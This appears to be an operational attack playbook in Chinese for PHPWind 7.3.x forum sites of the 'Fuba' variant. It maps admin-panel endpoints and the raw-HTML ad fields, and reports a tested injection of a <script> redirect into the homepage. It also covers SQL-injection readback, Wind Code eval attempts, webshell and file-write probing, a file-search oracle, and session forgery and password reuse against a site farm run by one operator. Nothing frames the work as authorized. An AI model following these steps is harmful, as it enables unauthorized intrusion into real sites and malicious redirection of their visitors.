# PHPWind 7.3.x 福吧/福建升级版：后台写入面与实测坑位

（`cms-admin-panel-write-safety` 的站型细节）

## 1. 站点特征
- GBK 编码、`pw_` 表前缀、`StrCode` XOR cookie、成员口令 = 明文 md5。
- 后台入口 `admin.php`（可能被 `db_adminfile` 改名）；功能面 100+ 个 `adminjob=`，设置页按 `adminjob=settings&admintype=<basic|safe|att|credit|reg|member|pcache|index|thread|read|other|fuba|fuba1|fuba2|fuba3|all>` 分组。
- 插件后台入口：`admin.php?adminjob=hack&hackset=<bank|medal|advert|autopost|nav|team|fbdtj|xqqiandao|qiandao|passport|new|blog|invite|toolcenter>`（`hack/*/index.php` 被 nginx 403，但插件后台页可正常打开）。

## 2. 原样渲染的代码槽位（福吧版实测）
`adminjob=settings&admintype=fuba|fuba1|fuba2|fuba3` 里全是站长的自定义代码字段，HTML/JS/CSS 直出页面：

| 字段 | 位置 |
|---|---|
| `config[fb_adv]` | 首页顶部广告槽（首页 head/header 区） |
| `config[fb_adv1]` `config[fb_adv2]` `config[fb_adv3]` | 首页其余广告位 |
| `config[fb_tzgg_a]` `config[fb_tzgg_b]` `config[fb_tzgg_c]` | 帖内/主题上下广告 |
| `config[fb_zcgg]` | 注册流程说明 |

- 实测：在 `config[fb_adv]` 值最前面追加 `<script>location.replace('https://…/');</script>`，首页命中、原广告图与开奖插件 iframe 全部保留。
- 这些值在库里是 `pw_config` 的 `db_<name>`（如 `db_fb_adv`），可用注入 `CHAR_LENGTH`/`HEX(LEFT(...))` 回读核对。

## 3. `pwcode`（自定义代码 / Wind Code）
- 表 `pw_windcode`：`name`(标签) `title` `icon` `pattern`(三个参数模式，空格分隔) `replacement`(替换规则，原样入库) `param` `descrip`。
- 表单：`action=add&step=2&name=&title=&icon=&param=&pattern[0..2]=&replace=&descrip=`；`param` 必须传标量（`param=1`），同时带 `param[]=1` 会让服务端拼出 `param=`（空）并报错，错误页会回显整条 `INSERT INTO pw_windcode SET …`。
- **代码默认不解析**：必须先在后台“信息发布”处打开全局开关。开关没开时，`job.php?action=preview` 预览与真实发帖都原样输出 `[tag]…[/tag]`。要验证 `/e` 类求值（PHP ≤ 5.4）先确认开关存在且已开启。

## 4. 写盘类动作（加固过的机上必失败，先判定）
- `adminjob=chmod`：13 条路径（`data` `data/sql_config.php` `data/bbscache` `data/tplcache` `data/groupdb` `data/style` `data/tmp` `attachment*` `topic`）实测全“需要设置777属性”。
- 附件上传：`.php` → `类型不符合准则`（白名单）；`.gif/.jpg` → `附件目录不可写(777)…`（文件系统墙）。
- 风格/CSS 编辑：`data/style/<style>_css.htm 不存在或不可写`。
- 数据备份 `adminjob=bakup&admintype=bakout`：**假成功**，提示已生成 `pw_<MMDD>_<10hex>_<n>.sql`，但文件清单里没有该文件。
- `adminjob=updatecache`/`sitemap` 返回 200/0B，不产生文件，也不会自动 chmod。
- 配置值→`data/bbscache/*.php` 的代码注入：值确实进文件（前台能看到字面串），但写入端 addslashes 转义，**不执行**；别在引号/反斜杠上耗轮次。

## 5. 后台情报两个高价值页
- `adminjob=safecheck&action=file`：整站文件清单（未知/被改/丢失 + 文件名/大小/mtime）→ 站长自定义文件与残留 webshell 一览。
- `adminjob=safecheck&action=search`：内容搜索 oracle，POST `keyword=<串>&dir[]=.` 返回命中的文件名 → 给不可读文件做危险函数画像（`unserialize(  ` `move_uploaded_file` `fwrite` …），也能确认某个 payload 是否落进某文件。

## 6. 已知上限
这类站群（同一操作者的 PHPWind 农场）应用层可拿到：未授权 SQL 注入读全库、伪造会话拿管理员、后台面板，但 **webshell/root 被运维侧只读文件系统 + DB 无 FILE 权限挡死**。开局先跑 `chmod` 与一次上传实测定路线，把预算放在会话伪造、口令复用与后台情报上。
